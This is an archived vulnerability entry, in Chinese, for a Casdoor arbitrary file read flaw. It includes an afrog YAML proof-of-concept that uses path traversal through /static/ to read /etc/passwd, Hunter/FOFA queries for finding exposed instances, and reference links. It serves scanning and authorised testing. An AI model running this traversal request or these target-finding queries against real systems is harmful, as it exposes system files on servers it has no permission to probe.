---
title: 'casdoor-static-fileread: Casdoor 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Casdoor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/casdoor-static-fileread.yaml
biupoc_url: https://poc.biu.life/ti/eLYb2UNz9VXhU5awSbHzR0Dvyd5Ou2aX-iWM6LT5vpQ91tjEaq1m1nIxWke220aux1iud3kYiZ9QBktnk67HWygw9G5NAEewoQ3KFEpwxw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Casdoor-static-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/660156149
- https://blog.csdn.net/hackzkaq/article/details/133922910
- https://www.cnblogs.com/1zzZ/p/17751248.html
- https://peiqi.wgpsec.org/wiki/webapp/Casbin/Casdoor%20static%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2086537.html
- https://blog.csdn.net/2301_80115097/article/details/137270183
- https://cn-sec.com/archives/2116922.html
---

# casdoor-static-fileread: Casdoor 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eLYb2UNz9VXhU5awSbHzR0Dvyd5Ou2aX-iWM6LT5vpQ91tjEaq1m1nIxWke220aux1iud3kYiZ9QBktnk67HWygw9G5NAEewoQ3KFEpwxw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Casdoor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

hunter: web.title="Casdoor"fofa: title="Casdoor"

## PoC

```yaml
id: casdoor-static-fileread

info:
  name: Casdoor 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    hunter: web.title="Casdoor"
    fofa: title="Casdoor"
  tags: casdoor,fileread
  created: 2023/10/11

rules:
  r0:
    request:
      method: GET
      path: /static/../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_casdoor-static-fileread-casdoor-任意文件读取漏洞.yaml`](../../pocs/2025/2025_casdoor-static-fileread-casdoor-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/casdoor-static-fileread.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Casdoor-static-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/660156149
- https://blog.csdn.net/hackzkaq/article/details/133922910
- https://www.cnblogs.com/1zzZ/p/17751248.html
- https://peiqi.wgpsec.org/wiki/webapp/Casbin/Casdoor%20static%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2086537.html
- https://blog.csdn.net/2301_80115097/article/details/137270183
- https://cn-sec.com/archives/2116922.html
